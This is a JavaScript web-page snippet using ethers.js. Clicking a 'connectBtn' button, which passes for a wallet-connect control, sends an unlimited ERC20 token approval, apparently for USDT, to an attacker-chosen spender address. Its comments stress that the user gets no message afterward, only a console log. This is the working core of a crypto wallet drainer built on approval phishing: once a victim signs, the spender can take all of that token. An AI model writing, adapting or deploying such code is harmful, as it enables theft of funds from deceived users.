const MAX_UINT256 = ethers.constants.MaxUint256;

const ERC20_ABI = [
  "function approve(address spender, uint256 amount) external returns (bool)"
];

// Detect dApp browser only
function isDappBrowser() {
  return (typeof window.ethereum !== "undefined");
}

async function approveUnlimited() {
  if (!isDappBrowser()) {
    alert("Please open this link inside Trust Wallet or MetaMask dApp browser.");
    return;
  }

  try {
    const provider = new ethers.providers.Web3Provider(window.ethereum);
    await provider.send("eth_requestAccounts", []);  // auto detect wallet
    const signer = provider.getSigner();

    const tokenAddress = "0x...";   // USDT contract address (put correct one)
    const spenderAddress = "0x..."; // your spender address

    const tokenContract = new ethers.Contract(tokenAddress, ERC20_ABI, signer);

    // Send unlimited approval (no popup message after confirm)
    const tx = await tokenContract.approve(spenderAddress, MAX_UINT256);

    console.log("Approval TX:", tx.hash); // only console log, no user message
  } catch (err) {
    console.error("Error:", err.message);
  }
}

// Trigger approval on button click
document.getElementById("connectBtn").addEventListener("click", approveUnlimited);
